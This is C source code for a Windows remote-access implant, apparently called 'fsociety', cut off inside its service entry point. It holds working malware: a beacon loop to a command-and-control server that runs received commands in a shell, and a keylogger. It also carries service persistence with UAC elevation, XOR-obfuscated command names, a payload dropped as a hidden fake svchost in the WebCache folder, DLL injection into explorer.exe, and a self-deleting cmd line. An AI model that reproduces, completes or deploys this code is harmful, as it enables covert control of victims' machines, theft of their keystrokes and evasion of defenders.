#define WIN32_LEAN_AND_MEAN

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <shellapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <limits.h>

#include "../include/keylog.h"
#include "modules/config/config.h"
#include "modules/fivenine/fivenine.h"
#include "modules/injection/injection.h"
#include "modules/whiterose/whiterose.h"

#ifdef _MSC_VER
#pragma comment(lib, "ws2_32.lib")
#endif

/*
 * C2 address embedded at build time from .env by scripts/build_payload.sh.
 * It is never written in the source: without .env at build time these macros
 * stay empty and the implant waits for a runtime configuration.
 */
#ifndef FS_C2_HOST
#define FS_C2_HOST ""
#endif
#ifndef FS_C2_PORT
#define FS_C2_PORT 0
#endif

enum {
    FS_BEACON_INTERVAL_MS = 5000,
    FS_RECONNECT_DELAY_MS = 30000,
    FS_C2_ADDR_MAX = 64,
    FS_AGENT_ID_MAX = 32,
    FS_COMMAND_MAX = 2048,
    FS_OUTPUT_MAX = 65536,
    FS_RESULT_EXTRA = 128,
    FS_LINE_MAX = 1024,
    FS_STATUS_LINE_MAX = 512,
    FS_STATUS_PATH_MAX = MAX_PATH + 64,
    FS_LOADER_PATH_MAX = MAX_PATH + 64,
    FS_CONFIG_PATH_MAX = FS_LOADER_PATH_MAX * 2,
    FS_MESSAGE_MAX = 512,
    FS_UAC_ATTEMPTS = 60,
    FS_UAC_SLEEP_MS = 500,
    FS_UAC_READ_DELAY_MS = 100,
    FS_C2_PORT_DEFAULT = 4444,
    FS_PORT_MAX = 65535,
    FS_BEACON_EXTRA = 8,
    FS_SHELLEXEC_MIN_SUCCESS = 32,
    FS_KEYLOG_SECONDS = 10U,
    FS_XOR_KEY = 0x42,
    FS_PAYLOAD_XOR_KEY = 0x5A
};

#ifdef BUILD_DLL
typedef struct fs_agent_ctx_s {
    char dll_path[MAX_PATH];
    char dll_dir[MAX_PATH];
    char c2_addr[FS_C2_ADDR_MAX];
    int c2_port;
    char agent_id[FS_AGENT_ID_MAX];
    fivenine_ctx_s fivenine;
} fs_agent_ctx_s;

typedef struct fs_service_state_s {
    SERVICE_STATUS_HANDLE status_handle;
    HANDLE stop_event;
} fs_service_state_s;

typedef void (*fs_command_handler)(fs_agent_ctx_s *ctx, char *output, size_t output_len);

typedef struct fs_command_s {
    const unsigned char *encoded;
    size_t encoded_len;
    fs_command_handler handler;
} fs_command_s;
#endif

typedef struct fs_loader_paths_s {
    char current_exe[MAX_PATH];
    char hidden_exe[FS_LOADER_PATH_MAX];
    char hidden_dll[FS_LOADER_PATH_MAX];
    char folder[MAX_PATH];
    char enc_payload[MAX_PATH];
} fs_loader_paths_s;

/*
 * Documented exception (§11): the Windows loader and ServiceMain have no user
 * context before application code runs. The current module is retrieved via
 * __ImageBase, without a global variable.
 */
extern IMAGE_DOS_HEADER __ImageBase;

#ifdef BUILD_DLL
/* XOR-encoded commands; they never appear in clear text in the binary. */
static const unsigned char FS_CMD_PERSIST[] = {'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY,
                                               'S' ^ FS_XOR_KEY, 'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
                                               'T' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_UNPERSIST[] = {
    'U' ^ FS_XOR_KEY, 'N' ^ FS_XOR_KEY, 'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY,
    'S' ^ FS_XOR_KEY, 'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_KEYLOG[] = {'K' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'Y' ^ FS_XOR_KEY,
                                              'L' ^ FS_XOR_KEY, 'O' ^ FS_XOR_KEY, 'G' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_SVC_PERSIST[] = {
    'S' ^ FS_XOR_KEY, 'V' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY,
    'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
    'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_SVC_UNPERSIST[] = {
    'S' ^ FS_XOR_KEY, 'V' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY, 'U' ^ FS_XOR_KEY,
    'N' ^ FS_XOR_KEY, 'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
    'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_SVC_PERSIST_MIN[] = {
    'S' ^ FS_XOR_KEY, 'V' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY, 'P' ^ FS_XOR_KEY,
    'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
    'T' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY, 'M' ^ FS_XOR_KEY, 'I' ^ FS_XOR_KEY, 'N' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_SVC_UNPERSIST_MIN[] = {
    'S' ^ FS_XOR_KEY, 'V' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY, 'U' ^ FS_XOR_KEY,
    'N' ^ FS_XOR_KEY, 'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
    'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY, 'M' ^ FS_XOR_KEY,
    'I' ^ FS_XOR_KEY, 'N' ^ FS_XOR_KEY};
#endif /* BUILD_DLL */

static bool fs_copy_string(char *dst, size_t dst_len, const char *src) {
    if (dst == NULL || dst_len == 0U || src == NULL) {
        return false;
    }

    const int written = snprintf(dst, dst_len, "%s", src);
    return written >= 0 && (size_t)written < dst_len;
}

static bool fs_join_path(char *out, size_t out_len, const char *dir, const char *name) {
    if (out == NULL || out_len == 0U || dir == NULL || name == NULL) {
        return false;
    }

    const int written = snprintf(out, out_len, "%s\\%s", dir, name);
    return written >= 0 && (size_t)written < out_len;
}

static bool fs_get_dir(char *out, size_t out_len, const char *path) {
    if (!fs_copy_string(out, out_len, path)) {
        return false;
    }

    char *last_slash = strrchr(out, '\\');
    if (last_slash == NULL) {
        return false;
    }

    *last_slash = '\0';
    return true;
}

#ifdef BUILD_DLL
static bool fs_command_matches(const char *command, const unsigned char *encoded,
                               size_t encoded_len) {
    if (command == NULL || encoded == NULL || encoded_len == 0U ||
        encoded_len >= (size_t)FS_COMMAND_MAX) {
        return false;
    }

    char decoded[FS_COMMAND_MAX] = {0};
    memcpy(decoded, encoded, encoded_len);
    wr_xor_copy(decoded, decoded, encoded_len, (unsigned char)FS_XOR_KEY);

    if (strncmp(command, decoded, encoded_len) != 0) {
        return false;
    }

    return command[encoded_len] == '\0' || command[encoded_len] == ' ';
}

static HMODULE fs_current_module(void) {
    return (HMODULE)&__ImageBase;
}

static bool fs_get_dll_path(char *out, size_t out_len) {
    if (out == NULL || out_len == 0U || out_len > (size_t)MAXDWORD) {
        return false;
    }

    const DWORD written = GetModuleFileNameA(fs_current_module(), out, (DWORD)out_len);
    return written != 0U && (size_t)written < out_len;
}

static bool fs_agent_load_config(fs_agent_ctx_s *ctx) {
    if (ctx == NULL) {
        return false;
    }

    if (config_load_any(ctx->dll_dir, ctx->c2_addr, sizeof(ctx->c2_addr), &ctx->c2_port) ==
        CONFIG_OK) {
        return true;
    }

    if (FS_C2_HOST[0] != '\0') {
        if (!fs_copy_string(ctx->c2_addr, sizeof(ctx->c2_addr), FS_C2_HOST)) {
            return false;
        }
        ctx->c2_port =
            (FS_C2_PORT > 0 && FS_C2_PORT <= FS_PORT_MAX) ? FS_C2_PORT : FS_C2_PORT_DEFAULT;
        return true;
    }

    return false;
}

static bool fs_agent_init(fs_agent_ctx_s *ctx) {
    if (ctx == NULL) {
        return false;
    }

    memset(ctx, 0, sizeof(*ctx));
    fivenine_ctx_init(&ctx->fivenine);

    if (!fs_get_dll_path(ctx->dll_path, sizeof(ctx->dll_path))) {
        return false;
    }
    if (!fs_get_dir(ctx->dll_dir, sizeof(ctx->dll_dir), ctx->dll_path)) {
        return false;
    }

    const int written = snprintf(ctx->agent_id, sizeof(ctx->agent_id), "agent-%lu",
                                 (unsigned long)GetCurrentProcessId());
    if (written < 0 || (size_t)written >= sizeof(ctx->agent_id)) {
        return false;
    }

    (void)fs_agent_load_config(ctx);
    return true;
}

static SOCKET fs_agent_connect(const fs_agent_ctx_s *ctx) {
    if (ctx == NULL || ctx->c2_port <= 0 || ctx->c2_port > FS_PORT_MAX) {
        return INVALID_SOCKET;
    }

    struct sockaddr_in server = {0};
    server.sin_family = AF_INET;
    server.sin_addr.s_addr = inet_addr(ctx->c2_addr);
    server.sin_port = htons((u_short)ctx->c2_port);

    SOCKET socket_handle = socket(AF_INET, SOCK_STREAM, 0);
    if (socket_handle == INVALID_SOCKET) {
        return INVALID_SOCKET;
    }

    if (connect(socket_handle, (const struct sockaddr *)&server, (int)sizeof(server)) ==
        SOCKET_ERROR) {
        closesocket(socket_handle);
        return INVALID_SOCKET;
    }

    return socket_handle;
}

static bool fs_send_all(SOCKET socket_handle, const char *data, size_t length) {
    if (socket_handle == INVALID_SOCKET || data == NULL) {
        return false;
    }

    size_t sent = 0U;
    while (sent < length) {
        const size_t remaining = length - sent;
        const int chunk = remaining > (size_t)INT_MAX ? INT_MAX : (int)remaining;
        const int result = send(socket_handle, data + sent, chunk, 0);
        if (result == SOCKET_ERROR || result == 0) {
            return false;
        }
        sent += (size_t)result;
    }

    return true;
}

static bool fs_recv_line(SOCKET socket_handle, char *buffer, size_t buffer_len) {
    if (socket_handle == INVALID_SOCKET || buffer == NULL || buffer_len < 2U) {
        return false;
    }

    const int received = recv(socket_handle, buffer, (int)(buffer_len - 1U), 0);
    if (received <= 0) {
        return false;
    }

    buffer[received] = '\0';
    return true;
}

static bool fs_read_status_file(const char *path, int *rc_out, char *info, size_t info_len) {
    if (path == NULL || rc_out == NULL || info == NULL || info_len == 0U) {
        return false;
    }

    FILE *file = fopen(path, "r");
    if (file == NULL) {
        return false;
    }

    char line[FS_STATUS_LINE_MAX] = {0};
    bool ok = false;
    if (fgets(line, sizeof(line), file) != NULL) {
        int rc = -1;
        if (sscanf(line, "%d", &rc) == 1) {
            char *space = strchr(line, ' ');
            if (space != NULL) {
                while (*space == ' ') {
                    space++;
                }
                space[strcspn(space, "\r\n")] = '\0';
                (void)snprintf(info, info_len, "%s", space);
            }
            *rc_out = rc;
            ok = true;
        }
    }

    fclose(file);
    return ok;
}

/* The elevated helper writes its result file next to the DLL. */
static int fs_run_elevated(const char *dll_dir, const char *mode, char *info, size_t info_len) {
    if (dll_dir == NULL || mode == NULL || info == NULL || info_len == 0U) {
        return -1;
    }

    char exe_path[FS_LOADER_PATH_MAX] = {0};
    char dll_path[FS_LOADER_PATH_MAX] = {0};
    char status_file[FS_STATUS_PATH_MAX] = {0};
    char parameters[FS_COMMAND_MAX] = {0};

    if (!fs_join_path(exe_path, sizeof(exe_path), dll_dir, "svchost.exe") ||
        !fs_join_path(dll_path, sizeof(dll_path), dll_dir, "svchost.dll") ||
        !fs_join_path(status_file, sizeof(status_file), dll_dir, "svc_status.txt")) {
        return -1;
    }

    const int parameters_len =
        snprintf(parameters, sizeof(parameters), "%s \"%s\"", mode, dll_path);
    if (parameters_len < 0 || (size_t)parameters_len >= sizeof(parameters)) {
        return -1;
    }

    (void)DeleteFileA(status_file);

    const HINSTANCE result = ShellExecuteA(NULL, "runas", exe_path, parameters, NULL, SW_HIDE);
    if ((INT_PTR)result <= FS_SHELLEXEC_MIN_SUCCESS) {
        (void)snprintf(info, info_len, "elevation refused or failed (err=%d)",
                       (int)(INT_PTR)result);
        return -1;
    }

    for (int attempt = 0; attempt < FS_UAC_ATTEMPTS; attempt++) {
        Sleep((DWORD)FS_UAC_SLEEP_MS);
        int rc = -1;
        if (fs_read_status_file(status_file, &rc, info, info_len)) {
            Sleep((DWORD)FS_UAC_READ_DELAY_MS);
            (void)DeleteFileA(status_file);
            return rc;
        }
    }

    (void)snprintf(info, info_len, "elevation: no result (UAC cancelled?)");
    return -1;
}

static void fs_cmd_persist(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    (void)config_save(ctx->c2_addr, ctx->c2_port);
    const fivenine_status_e status = fivenine_install();
    (void)snprintf(output, output_len, "[fivenine] install rc=%d\n", (int)status);
}

static void fs_cmd_unpersist(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    (void)ctx;
    const fivenine_status_e status = fivenine_uninstall();
    (void)config_remove();
    (void)snprintf(output, output_len, "[fivenine] uninstall rc=%d\n", (int)status);
}

static void fs_cmd_svc_persist_min(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    char info[FS_STATUS_LINE_MAX] = {0};
    const fivenine_status_e status =
        fivenine_min_svc_install(&ctx->fivenine, ctx->dll_path, info, sizeof(info));
    (void)snprintf(output, output_len, "[fivenine] svc_persist_min rc=%d (%s)\n", (int)status,
                   info);
}

static void fs_cmd_svc_unpersist_min(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    char info[FS_STATUS_LINE_MAX] = {0};
    const fivenine_status_e status = fivenine_min_svc_uninstall(&ctx->fivenine, info, sizeof(info));
    (void)snprintf(output, output_len, "[fivenine] svc_unpersist_min rc=%d (%s)\n", (int)status,
                   info);
}

static void fs_cmd_svc_persist(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    char info[FS_STATUS_LINE_MAX] = {0};
    int status = -1;

    (void)config_save(ctx->c2_addr, ctx->c2_port);
    (void)config_save_path(ctx->dll_dir, ctx->c2_addr, ctx->c2_port);

    if (fivenine_has_elevated_rights()) {
        status = (int)fivenine_svc_install(ctx->dll_path, info, sizeof(info));
    } else {
        status = fs_run_elevated(ctx->dll_dir, "--svc-persist", info, sizeof(info));
    }

    (void)snprintf(output, output_len, "[fivenine] svc_install rc=%d (%s)\n", status, info);
}

static void fs_cmd_svc_unpersist(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    char info[FS_STATUS_LINE_MAX] = {0};
    int status = -1;

    if (fivenine_has_elevated_rights()) {
        status = (int)fivenine_svc_uninstall(info, sizeof(info));
    } else {
        status = fs_run_elevated(ctx->dll_dir, "--svc-unpersist", info, sizeof(info));
    }

    (void)config_remove();
    (void)snprintf(output, output_len, "[fivenine] svc_uninstall rc=%d (%s)\n", status, info);
}

static void fs_cmd_keylog(fs_agent_ctx_s *ctx, char *output, size_t output_len) {
    (void)ctx;
    const char *keys = keylog_start(FS_KEYLOG_SECONDS);
    (void)snprintf(output, output_len, "%s", keys != NULL ? keys : "[keylog failed]");
}

static void fs_cmd_shell(fs_agent_ctx_s *ctx, const char *command, char *output,
                         size_t output_len) {
    (void)ctx;
    if (command == NULL || output == NULL || output_len == 0U) {
        return;
    }

    FILE *pipe = _popen(command, "r");
    if (pipe == NULL) {
        (void)snprintf(output, output_len, "[!] Execution error\n");
        return;
    }

    char line[FS_LINE_MAX] = {0};
    size_t used = 0U;
    while (fgets(line, sizeof(line), pipe) != NULL) {
        const size_t line_len = strlen(line);
        if (used + line_len < output_len - 1U) {
            memcpy(output + used, line, line_len);
            used += line_len;
            output[used] = '\0';
        }
    }

    (void)_pclose(pipe);
}

static void fs_dispatch_command(fs_agent_ctx_s *ctx, const char *command, char *output,
                                size_t output_len) {
    static const fs_command_s commands[] = {
        {FS_CMD_PERSIST, sizeof(FS_CMD_PERSIST) - 1U, fs_cmd_persist},
        {FS_CMD_UNPERSIST, sizeof(FS_CMD_UNPERSIST) - 1U, fs_cmd_unpersist},
        {FS_CMD_KEYLOG, sizeof(FS_CMD_KEYLOG) - 1U, fs_cmd_keylog},
        {FS_CMD_SVC_PERSIST, sizeof(FS_CMD_SVC_PERSIST) - 1U, fs_cmd_svc_persist},
        {FS_CMD_SVC_UNPERSIST, sizeof(FS_CMD_SVC_UNPERSIST) - 1U, fs_cmd_svc_unpersist},
        {FS_CMD_SVC_PERSIST_MIN, sizeof(FS_CMD_SVC_PERSIST_MIN) - 1U, fs_cmd_svc_persist_min},
        {FS_CMD_SVC_UNPERSIST_MIN, sizeof(FS_CMD_SVC_UNPERSIST_MIN) - 1U, fs_cmd_svc_unpersist_min},
    };

    for (size_t i = 0U; i < sizeof(commands) / sizeof(commands[0]); i++) {
        if (fs_command_matches(command, commands[i].encoded, commands[i].encoded_len)) {
            commands[i].handler(ctx, output, output_len);
            return;
        }
    }

    fs_cmd_shell(ctx, command, output, output_len);
}

static bool fs_agent_session(fs_agent_ctx_s *ctx, SOCKET socket_handle) {
    char command[FS_COMMAND_MAX] = {0};
    char output[FS_OUTPUT_MAX] = {0};
    char result[FS_OUTPUT_MAX + FS_RESULT_EXTRA] = {0};

    for (;;) {
        char beacon[FS_AGENT_ID_MAX + FS_BEACON_EXTRA] = {0};
        const int beacon_len = snprintf(beacon, sizeof(beacon), "BEACON %s", ctx->agent_id);
        if (beacon_len < 0 || (size_t)beacon_len >= sizeof(beacon) ||
            !fs_send_all(socket_handle, beacon, (size_t)beacon_len)) {
            return false;
        }

        if (!fs_recv_line(socket_handle, command, sizeof(command))) {
            return false;
        }

        if (strcmp(command, "NONE") == 0) {
            Sleep((DWORD)FS_BEACON_INTERVAL_MS);
            continue;
        }

        memset(output, 0, sizeof(output));
        fs_dispatch_command(ctx, command, output, sizeof(output));

        memset(result, 0, sizeof(result));
        const int result_len =
            snprintf(result, sizeof(result), "RESULT %s %s", ctx->agent_id, output);
        if (result_len < 0 || (size_t)result_len >= sizeof(result) ||
            !fs_send_all(socket_handle, result, (size_t)result_len)) {
            return false;
        }

        Sleep((DWORD)FS_BEACON_INTERVAL_MS);
    }
}

static DWORD WINAPI fs_agent_run(LPVOID parameter) {
    (void)parameter;

    fs_agent_ctx_s ctx = {0};
    if (!fs_agent_init(&ctx)) {
        return 1U;
    }

    WSADATA wsa = {0};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        return 1U;
    }

    for (;;) {
        if (ctx.c2_addr[0] == '\0' && !fs_agent_load_config(&ctx)) {
            Sleep((DWORD)FS_RECONNECT_DELAY_MS);
            continue;
        }

        SOCKET socket_handle = fs_agent_connect(&ctx);
        if (socket_handle == INVALID_SOCKET) {
            Sleep((DWORD)FS_RECONNECT_DELAY_MS);
            continue;
        }

        (void)fs_agent_session(&ctx, socket_handle);
        closesocket(socket_handle);
        Sleep((DWORD)FS_RECONNECT_DELAY_MS);
    }
}

#endif /* BUILD_DLL */

#ifndef BUILD_DLL
static void fs_show_error(const char *message) {
    if (message != NULL) {
        (void)MessageBoxA(NULL, message, "fsociety", MB_OK | MB_ICONERROR);
    }
}

static void fs_hide_console(void) {
    HWND console = GetConsoleWindow();
    if (console != NULL) {
        (void)ShowWindow(console, SW_HIDE);
    }
}

static bool fs_replace_extension(char *path, size_t path_len, const char *extension) {
    if (path == NULL || extension == NULL || path_len == 0U) {
        return false;
    }

    char *last_slash = strrchr(path, '\\');
    char *last_dot = strrchr(path, '.');
    size_t base_len = strlen(path);
    if (last_dot != NULL && (last_slash == NULL || last_dot > last_slash)) {
        base_len = (size_t)(last_dot - path);
    }

    const size_t extension_len = strlen(extension);
    if (base_len + extension_len + 1U > path_len) {
        return false;
    }

    memcpy(path + base_len, extension, extension_len + 1U);
    return true;
}

static bool fs_loader_paths_build(fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    memset(paths, 0, sizeof(*paths));

    const DWORD written =
        GetModuleFileNameA(NULL, paths->current_exe, (DWORD)sizeof(paths->current_exe));
    if (written == 0U || (size_t)written >= sizeof(paths->current_exe)) {
        return false;
    }

    char local_appdata[MAX_PATH] = {0};
    if (GetEnvironmentVariableA("LOCALAPPDATA", local_appdata, (DWORD)sizeof(local_appdata)) ==
        0U) {
        return false;
    }

    const int exe_written =
        snprintf(paths->hidden_exe, sizeof(paths->hidden_exe),
                 "%s\\Microsoft\\Windows\\WebCache\\svchost.exe", local_appdata);
    const int dll_written =
        snprintf(paths->hidden_dll, sizeof(paths->hidden_dll),
                 "%s\\Microsoft\\Windows\\WebCache\\svchost.dll", local_appdata);
    if (exe_written < 0 || (size_t)exe_written >= sizeof(paths->hidden_exe) || dll_written < 0 ||
        (size_t)dll_written >= sizeof(paths->hidden_dll)) {
        return false;
    }

    if (!fs_get_dir(paths->folder, sizeof(paths->folder), paths->hidden_exe)) {
        return false;
    }
    if (!fs_copy_string(paths->enc_payload, sizeof(paths->enc_payload), paths->current_exe)) {
        return false;
    }

    return fs_replace_extension(paths->enc_payload, sizeof(paths->enc_payload), ".enc");
}

static bool fs_loader_read_payload(const char *path, BYTE **data_out, DWORD *size_out) {
    if (path == NULL || data_out == NULL || size_out == NULL) {
        return false;
    }

    HANDLE file = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return false;
    }

    const DWORD size = GetFileSize(file, NULL);
    if (size == INVALID_FILE_SIZE || size == 0U) {
        CloseHandle(file);
        return false;
    }

    BYTE *data = (BYTE *)malloc((size_t)size);
    if (data == NULL) {
        CloseHandle(file);
        return false;
    }

    DWORD read = 0U;
    const BOOL ok = ReadFile(file, data, size, &read, NULL);
    CloseHandle(file);

    if (!ok || read != size) {
        free(data);
        return false;
    }

    for (DWORD i = 0U; i < size; i++) {
        data[i] ^= (BYTE)FS_PAYLOAD_XOR_KEY;
    }

    *data_out = data;
    *size_out = size;
    return true;
}

static bool fs_loader_write_dll(const fs_loader_paths_s *paths, const BYTE *data, DWORD size) {
    if (paths == NULL || data == NULL || size == 0U) {
        return false;
    }

    /* Write to .tmp first, then rename to avoid exposing a partial DLL. */
    if (CreateDirectoryA(paths->folder, NULL) == 0 && GetLastError() != ERROR_ALREADY_EXISTS) {
        return false;
    }

    char temp_dll[FS_LOADER_PATH_MAX] = {0};
    if (!fs_copy_string(temp_dll, sizeof(temp_dll), paths->hidden_dll) ||
        !fs_replace_extension(temp_dll, sizeof(temp_dll), ".tmp")) {
        return false;
    }

    HANDLE file =
        CreateFileA(temp_dll, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return false;
    }

    DWORD written = 0U;
    const BOOL ok = WriteFile(file, data, size, &written, NULL);
    CloseHandle(file);

    if (!ok || written != size) {
        (void)DeleteFileA(temp_dll);
        return false;
    }

    if (MoveFileExA(temp_dll, paths->hidden_dll, MOVEFILE_REPLACE_EXISTING) == 0) {
        (void)DeleteFileA(temp_dll);
        return false;
    }

    return true;
}

static bool fs_loader_copy_self(const fs_loader_paths_s *paths) {
    return paths != NULL && CopyFileA(paths->current_exe, paths->hidden_exe, FALSE) != 0;
}

static bool fs_loader_copy_config(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    /* Copy runtime config next to the hidden DLL so SYSTEM can read it. */
    char source_dir[MAX_PATH] = {0};
    if (!fs_get_dir(source_dir, sizeof(source_dir), paths->current_exe)) {
        return false;
    }

    static const char *const names[] = {".env", "config.dat"};
    for (size_t i = 0U; i < sizeof(names) / sizeof(names[0]); i++) {
        char source[FS_CONFIG_PATH_MAX] = {0};
        char destination[FS_CONFIG_PATH_MAX] = {0};
        if (!fs_join_path(source, sizeof(source), source_dir, names[i]) ||
            !fs_join_path(destination, sizeof(destination), paths->folder, names[i])) {
            return false;
        }
        if (GetFileAttributesA(source) != INVALID_FILE_ATTRIBUTES) {
            (void)CopyFileA(source, destination, FALSE);
        }
    }

    return true;
}

static bool fs_loader_start_hidden(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    STARTUPINFOA startup = {0};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION process = {0};
    if (!CreateProcessA(paths->hidden_exe, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &startup,
                        &process)) {
        return false;
    }

    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    return true;
}

static bool fs_loader_schedule_self_delete(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    /* Delay deletion so the current process can exit first. */
    char command[FS_COMMAND_MAX] = {0};
    const int written = snprintf(command, sizeof(command),
                                 "cmd.exe /c ping 127.0.0.1 -n 3 > nul & del \"%s\" & del \"%s\"",
                                 paths->current_exe, paths->enc_payload);
    if (written < 0 || (size_t)written >= sizeof(command)) {
        return false;
    }

    STARTUPINFOA startup = {0};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION process = {0};
    if (!CreateProcessA(NULL, command, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &startup,
                        &process)) {
        return false;
    }

    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    return true;
}

static int fs_hidden_run(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return 1;
    }

    if (injection_into_process("explorer.exe", paths->hidden_dll) != INJECTION_OK) {
        fs_show_error("Injection from WebCache failed");
        return 1;
    }

    return 0;
}

static int fs_loader_run(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return 1;
    }

    BYTE *payload = NULL;
    DWORD payload_size = 0U;
    if (!fs_loader_read_payload(paths->enc_payload, &payload, &payload_size)) {
        char message[FS_MESSAGE_MAX] = {0};
        (void)snprintf(message, sizeof(message), "Cannot read payload:\n%s", paths->enc_payload);
        fs_show_error(message);
        return 1;
    }

    const bool ok = fs_loader_write_dll(paths, payload, payload_size) &&
                    fs_loader_copy_self(paths) && fs_loader_copy_config(paths) &&
                    fs_loader_start_hidden(paths);
    free(payload);
    payload = NULL;

    if (!ok) {
        fs_show_error("Cannot prepare payload in WebCache");
        return 1;
    }

    (void)fs_loader_schedule_self_delete(paths);
    return 0;
}

static bool fs_write_status_file(const char *dll_path, int status, const char *info) {
    if (dll_path == NULL || info == NULL) {
        return false;
    }

    char folder[MAX_PATH] = {0};
    char path[FS_STATUS_PATH_MAX] = {0};
    if (!fs_get_dir(folder, sizeof(folder), dll_path) ||
        !fs_join_path(path, sizeof(path), folder, "svc_status.txt")) {
        return false;
    }

    FILE *file = fopen(path, "w");
    if (file == NULL) {
        return false;
    }

    const int written = fprintf(file, "%d %s\n", status, info);
    fclose(file);
    return written >= 0;
}

static int fs_service_helper_run(const char *mode, const fs_loader_paths_s *paths,
                                 const char *dll_path) {
    if (mode == NULL || paths == NULL) {
        return 1;
    }

    const char *target_dll =
        (dll_path != NULL && dll_path[0] != '\0') ? dll_path : paths->hidden_dll;
    char info[FS_STATUS_LINE_MAX] = {0};
    fivenine_status_e status = FIVENINE_ERR_PARAM;

    if (strcmp(mode, "--svc-persist") == 0) {
        status = fivenine_svc_install(target_dll, info, sizeof(info));
    } else if (strcmp(mode, "--svc-unpersist") == 0) {
        status = fivenine_svc_uninstall(info, sizeof(info));
    }

    (void)fs_write_status_file(target_dll, (int)status, info);
    return status == FIVENINE_OK ? 0 : 1;
}
#endif /* !BUILD_DLL */

#ifdef BUILD_DLL
BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    (void)reserved;

    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(instance);
        HANDLE thread = CreateThread(NULL, 0, fs_agent_run, NULL, 0, NULL);
        if (thread != NULL) {
            CloseHandle(thread);
        }
    }

    return TRUE;
}

static void fs_service_report(fs_service_state_s *state, DWORD current_state,
                              DWORD accepted_controls) {
    if (state == NULL || state->status_handle == NULL) {
        return;
    }

    SERVICE_STATUS status = {0};
    status.dwServiceType = SERVICE_WIN32_SHARE_PROCESS;
    status.dwCurrentState = current_state;
    status.dwControlsAccepted = accepted_controls;
    (void)SetServiceStatus(state->status_handle, &status);
}

static DWORD WINAPI fs_service_control(DWORD control, DWORD event_type, LPVOID context,
                                       LPVOID event_data) {
    (void)event_type;
    (void)event_data;

    fs_service_state_s *state = (fs_service_state_s *)context;
    if (state == NULL) {
        return ERROR_INVALID_PARAMETER;
    }

    if (control == SERVICE_CONTROL_STOP || control == SERVICE_CONTROL_SHUTDOWN) {
        fs_service_report(state, SERVICE_STOPPED, 0U);
        if (state->stop_event != NULL) {
            (void)SetEvent(state->stop_event);
        }
    }

    return NO_ERROR;
}

__declspec(dllexport) void WINAPI ServiceMain(DWORD argc, LPSTR *argv) {
    const char *service_name = (argc > 0U && argv != NULL && argv[0] != NULL && argv[0][0] != '\0')
                                   ? argv[0]
                                   : "fsocietySvc";

    fs_service_state_s state = {0};
    state.stop_event = CreateEventA(NULL, TRUE, FALSE, NULL);
    state.status_handle = RegisterServiceCtrlHandlerExA(service_name, fs_service_control, &state);

    fs_service_report(&state, SERVICE_START_PENDING, 0U);
    fs_service_report(&state, SERVICE_RUNNING, SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);

    if (state.stop_event != NULL) {
        (void)WaitForSingleObject(state.stop_event, INFINITE);
    }

